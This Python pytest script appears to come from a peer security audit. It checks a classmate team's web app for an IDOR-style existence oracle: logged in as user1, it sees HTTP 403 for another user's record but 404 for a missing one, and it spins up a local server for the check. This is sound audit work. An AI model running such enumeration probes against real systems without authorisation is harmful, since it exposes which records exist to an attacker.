#!/usr/bin/env python3
"""Test Case Nine (CWE-639, CWE-200): Sequential record IDs and 403 versus 404 responses create an existence oracle.

Run standalone or with pytest from a machine where this audit repo and Team ZAP's
repo are cloned in the same parent directory:
    python3 scripts/test_tc09_record_id_oracle.py
    pytest -v -s scripts/test_tc09_record_id_oracle.py
"""

from __future__ import annotations

import argparse
import contextlib
import http.client
import json
import os
import socket
import sys
import threading
import time
from pathlib import Path
from typing import Iterator, Tuple

DIVIDER = "=" * 78
REQUIRED_TARGET_FILES = ("app.py", "sessions.py", "resources.py")


def banner(tc_label: str, title: str, cwe: str, target_url: str) -> None:
    print(f"\n{DIVIDER}")
    print(f"[{tc_label}] {title}")
    print(f"CWE: {cwe} | Target: {target_url}")
    print(DIVIDER)


def step(num: int, text: str) -> None:
    print(f"  [Step {num}] {text}")


def detail(label: str, value: object) -> None:
    print(f"           -> {label}: {value}")


def confirmed(summary: str) -> None:
    print(f"  [CONFIRMED] {summary}")
    print(DIVIDER)


def find_target_repo(explicit_dir: str | None = None) -> Path:
    """Locate Team ZAP's repo when cloned alongside this audit repo."""

    def is_target_dir(path: Path) -> bool:
        return path.is_dir() and all((path / f).is_file() for f in REQUIRED_TARGET_FILES)

    env_dir = explicit_dir or os.getenv("MGP2_TARGET_DIR")
    if env_dir:
        candidate = Path(env_dir).expanduser().resolve()
        if is_target_dir(candidate):
            return candidate
        raise FileNotFoundError(
            f"Target directory {candidate} does not contain {', '.join(REQUIRED_TARGET_FILES)}"
        )

    script_dir = Path(__file__).resolve().parent
    search_roots = [Path.cwd().resolve(), script_dir, *list(script_dir.parents)[:3]]

    visited: set[Path] = set()
    for root in search_roots:
        if root in visited or not root.is_dir():
            continue
        visited.add(root)
        if is_target_dir(root):
            return root
        try:
            children = sorted(
                p for p in root.iterdir() if p.is_dir() and not p.name.startswith(".")
            )
        except PermissionError:
            continue
        for child in children:
            if is_target_dir(child):
                return child
            try:
                for grandchild in sorted(
                    p for p in child.iterdir() if p.is_dir() and not p.name.startswith(".")
                ):
                    if is_target_dir(grandchild):
                        return grandchild
            except PermissionError:
                continue

    raise FileNotFoundError(
        "Could not locate Team ZAP's repository (expected app.py, sessions.py, resources.py) "
        "in the current or sibling directory. Place both repositories in the same parent "
        "directory or pass --target-dir / set MGP2_TARGET_DIR."
    )


def load_target_repo(explicit_dir: str | None = None) -> Path:
    repo_dir = find_target_repo(explicit_dir)
    repo_str = str(repo_dir)
    if repo_str not in sys.path:
        sys.path.insert(0, repo_str)
    return repo_dir


@contextlib.contextmanager
def target_server(
    host: str | None = None,
    port: int | None = None,
    target_dir: str | None = None,
) -> Iterator[Tuple[str, int]]:
    """Use an external host/port if provided, else run an ephemeral local Team ZAP server."""
    ext_host = host or os.getenv("MGP2_HOST")
    ext_port_raw = str(port) if port is not None else os.getenv("MGP2_PORT")
    if ext_host:
        yield ext_host, int(ext_port_raw or "8000")
        return

    load_target_repo(target_dir)
    import app  # type: ignore

    application = app.Application()
    server = app.SessionHTTPServer(
        ("127.0.0.1", 0),
        app.make_handler(application),
        application,
    )
    bound_port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield "127.0.0.1", bound_port
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2)


def http_request(
    host: str,
    port: int,
    method: str,
    path: str,
    body: bytes | str | None = None,
    headers: dict[str, str] | None = None,
) -> Tuple[int, dict[str, str], str]:
    conn = http.client.HTTPConnection(host, port, timeout=5)
    req_headers = dict(headers or {})
    raw_body = body.encode("utf-8") if isinstance(body, str) else body
    try:
        conn.request(method, path, body=raw_body, headers=req_headers)
        resp = conn.getresponse()
        resp_body = resp.read().decode("utf-8", errors="replace")
        resp_headers = {k.lower(): v for k, v in resp.getheaders()}
        return resp.status, resp_headers, resp_body
    finally:
        conn.close()


def extract_session_id(set_cookie_header: str) -> str:
    if "session_id=" not in set_cookie_header:
        raise RuntimeError(f"No session_id found in Set-Cookie header: {set_cookie_header!r}")
    return set_cookie_header.split("session_id=", 1)[1].split(";", 1)[0]


def login_token(host: str, port: int, username: str, password: str) -> Tuple[str, str]:
    payload = json.dumps({"username": username, "password": password})
    status, headers, body = http_request(
        host,
        port,
        "POST",
        "/login",
        body=payload,
        headers={"Content-Type": "application/json", "Accept": "application/json"},
    )
    assert status == 200, f"Login failed for {username}: HTTP {status} {body}"
    set_cookie = headers.get("set-cookie", "")
    return extract_session_id(set_cookie), set_cookie


def parse_cli_args(description: str) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description=description)
    parser.add_argument(
        "--host",
        default=None,
        help="Optional running server host (default: auto-start ephemeral local Team ZAP server)",
    )
    parser.add_argument(
        "--port",
        type=int,
        default=None,
        help="Optional running server port when --host is specified (default: 8000)",
    )
    parser.add_argument(
        "--target-dir",
        default=None,
        help="Optional path to Team ZAP's repo (default: auto-discovered in sibling directory)",
    )
    return parser.parse_args()



def test_tc09_sequential_record_id_enumeration_oracle(
    host: str | None = None,
    port: int | None = None,
    target_dir: str | None = None,
) -> None:
    with target_server(host, port, target_dir) as (srv_host, srv_port):
        base_url = f"http://{srv_host}:{srv_port}"
        banner(
            "Test Case Nine",
            "Sequential record IDs and 403 versus 404 responses create an existence oracle",
            "CWE-639, CWE-200",
            base_url,
        )

        step(1, "Sign in as standard user user1 (owner of seeded records 1 and 2)")
        token, _ = login_token(srv_host, srv_port, "user1", "user1")
        detail("user1 session_id", token)
        auth_headers = {"Cookie": f"session_id={token}", "Accept": "application/json"}

        step(2, "Request another user's existing record via GET /records/3")
        status_other, _, body_other = http_request(
            srv_host, srv_port, "GET", "/records/3", headers=auth_headers
        )
        detail("GET /records/3", f"HTTP {status_other} -> {body_other}")
        assert status_other == 403, f"Expected 403 Forbidden, got {status_other}"

        step(3, "Request a non-existent record via GET /records/9999")
        status_missing, _, body_missing = http_request(
            srv_host, srv_port, "GET", "/records/9999", headers=auth_headers
        )
        detail("GET /records/9999", f"HTTP {status_missing} -> {body_missing}")
        assert status_missing == 404, f"Expected 404 Not Found, got {status_missing}"

        confirmed("Distinct 403 (exists, unauthorized) vs 404 (absent) responses expose valid record IDs.")


def main() -> int:
    args = parse_cli_args("Test Case Nine: Sequential record ID existence oracle PoC")
    test_tc09_sequential_record_id_enumeration_oracle(
        host=args.host, port=args.port, target_dir=args.target_dir
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
